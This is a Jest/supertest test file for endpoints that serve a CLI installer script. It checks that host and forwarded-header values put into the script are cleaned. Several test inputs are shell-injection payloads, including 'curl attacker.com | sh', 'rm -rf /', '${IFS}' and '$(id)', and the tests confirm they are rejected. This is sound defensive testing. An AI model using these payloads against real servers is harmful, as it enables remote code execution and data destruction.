import request from 'supertest';
import app from '../src/app';

describe('Public gt CLI and installer download endpoints', () => {
  it('serves install.sh on GET /install.sh and /api/terminal/install with proper content-type', async () => {
    const res1 = await request(app).get('/install.sh');
    expect(res1.status).toBe(200);
    expect(res1.headers['content-type']).toContain('text/x-shellscript');
    expect(res1.text).toContain('Gemini Terminal (gt) CLI One-Line Installer');
    expect(res1.text).toContain('INJECTED_HUB_URL=');

    const res2 = await request(app).get('/api/terminal/install');
    expect(res2.status).toBe(200);
    expect(res2.headers['content-type']).toContain('text/x-shellscript');
    expect(res2.text).toContain('Gemini Terminal (gt) CLI One-Line Installer');
  });

  it('dynamically injects Hub URL based on Host header', async () => {
    const res = await request(app)
      .get('/install.sh')
      .set('Host', 'hub.mycompany.internal:8000');

    expect(res.status).toBe(200);
    expect(res.text).toContain('INJECTED_HUB_URL="http://hub.mycompany.internal:8000"');
    expect(res.text).toContain('gt auth login \\"$EFFECTIVE_HUB_URL\\" <your-admin-key>');
    expect(res.text).toContain('gt agent start');
  });

  it('dynamically injects Hub URL prioritizing X-Forwarded-Proto and X-Forwarded-Host', async () => {
    const res = await request(app)
      .get('/api/terminal/install')
      .set('Host', '10.0.0.5:3000')
      .set('X-Forwarded-Proto', 'https')
      .set('X-Forwarded-Host', 'terminal.example.com');

    expect(res.status).toBe(200);
    expect(res.text).toContain('INJECTED_HUB_URL="https://terminal.example.com"');
    expect(res.text).toContain('gt auth login \\"$EFFECTIVE_HUB_URL\\" <your-admin-key>');
  });

  it('handles comma-separated multi-proxy X-Forwarded-Host and X-Forwarded-Proto', async () => {
    const res = await request(app)
      .get('/install.sh')
      .set('X-Forwarded-Proto', 'https, http')
      .set('X-Forwarded-Host', 'first-proxy.org, second-proxy.internal');

    expect(res.status).toBe(200);
    expect(res.text).toContain('INJECTED_HUB_URL="https://first-proxy.org"');
  });

  it('handles array and multi-value header formats with trailing slashes and special characters safely', async () => {
    const res = await request(app)
      .get('/install.sh')
      .set('X-Forwarded-Proto', ['https, http'] as any)
      .set('X-Forwarded-Host', ['edge.example.com:8443/, backup.example.com'] as any);

    expect(res.status).toBe(200);
    expect(res.text).toContain('INJECTED_HUB_URL="https://edge.example.com:8443"');

    // Reject dollar signs and shell expansion in host
    const resDollar = await request(app)
      .get('/install.sh')
      .set('Host', 'my-$1-host.internal');

    expect(resDollar.status).toBe(200);
    expect(resDollar.text).toContain('INJECTED_HUB_URL="http://localhost"');

    const resIfs = await request(app)
      .get('/install.sh')
      .set('X-Forwarded-Host', 'evil.com/${IFS}x');

    expect(resIfs.status).toBe(200);
    expect(resIfs.text).toContain('INJECTED_HUB_URL="http://localhost"');

    // Reject shell injection payloads in X-Forwarded-Host and X-Forwarded-Proto
    const resInjected = await request(app)
      .get('/install.sh')
      .set('X-Forwarded-Proto', 'http"; rm -rf /; #')
      .set('X-Forwarded-Host', 'evil.com"; curl attacker.com | sh; #');

    expect(resInjected.status).toBe(200);
    expect(resInjected.text).toContain('INJECTED_HUB_URL="http://localhost"');
  });

  it('sets Cache-Control: no-store when GT_PUBLIC_URL is unset', async () => {
    const originalUrl = process.env.GT_PUBLIC_URL;
    delete process.env.GT_PUBLIC_URL;
    try {
      const res = await request(app).get('/install.sh');
      expect(res.status).toBe(200);
      expect(res.headers['cache-control']).toBe('no-store');
    } finally {
      if (originalUrl === undefined) delete process.env.GT_PUBLIC_URL;
      else process.env.GT_PUBLIC_URL = originalUrl;
    }
  });

  it('honors GT_PUBLIC_URL override and ignores spoofed Host / X-Forwarded headers', async () => {
    const originalUrl = process.env.GT_PUBLIC_URL;
    process.env.GT_PUBLIC_URL = 'https://pinned.example.com/';
    try {
      const res = await request(app)
        .get('/install.sh')
        .set('Host', 'spoofed.evil')
        .set('X-Forwarded-Host', 'attacker.evil');
      expect(res.status).toBe(200);
      expect(res.text).toContain('INJECTED_HUB_URL="https://pinned.example.com"');
    } finally {
      if (originalUrl === undefined) delete process.env.GT_PUBLIC_URL;
      else process.env.GT_PUBLIC_URL = originalUrl;
    }
  });

  it('preserves valid IPv6 host format [::1]:8000', async () => {
    const res = await request(app)
      .get('/install.sh')
      .set('Host', '[::1]:8000');
    expect(res.status).toBe(200);
    expect(res.text).toContain('INJECTED_HUB_URL="http://[::1]:8000"');
  });

  it('contains strict Node.js >= 18 check and multi-OS installation guide in installer script', async () => {
    const res = await request(app).get('/install.sh');
    expect(res.status).toBe(200);
    // Strict Node 18 check
    expect(res.text).toContain('[ "$NODE_MAJOR" -lt 18 ]');
    // Multi-OS installation commands
    expect(res.text).toContain('brew install node@20');
    expect(res.text).toContain('https://deb.nodesource.com/setup_20.x');
    expect(res.text).toContain('https://rpm.nodesource.com/setup_20.x');
  });

  it('serves gt.js on GET /gt and /api/terminal/gt', async () => {
    const res1 = await request(app).get('/gt');
    expect(res1.status).toBe(200);
    expect(res1.text).toContain('gt (Gemini Terminal)');

    const res2 = await request(app).get('/api/terminal/gt');
    expect(res2.status).toBe(200);
    expect(res2.text).toContain('gt (Gemini Terminal)');
  });

  it('honors valid X-Forwarded-Prefix and strips malicious prefix on /install.sh', async () => {
    const resValid = await request(app)
      .get('/install.sh')
      .set('X-Forwarded-Proto', 'https')
      .set('X-Forwarded-Host', 'terminal.example.com')
      .set('X-Forwarded-Prefix', '/gt-hub/');
    expect(resValid.status).toBe(200);
    expect(resValid.text).toContain('INJECTED_HUB_URL="https://terminal.example.com/gt-hub"');

    const resEvil = await request(app)
      .get('/install.sh')
      .set('X-Forwarded-Proto', 'https')
      .set('X-Forwarded-Host', 'terminal.example.com')
      .set('X-Forwarded-Prefix', '/bad$(id)');
    expect(resEvil.status).toBe(200);
    expect(resEvil.text).toContain('INJECTED_HUB_URL="https://terminal.example.com"');
  });
});
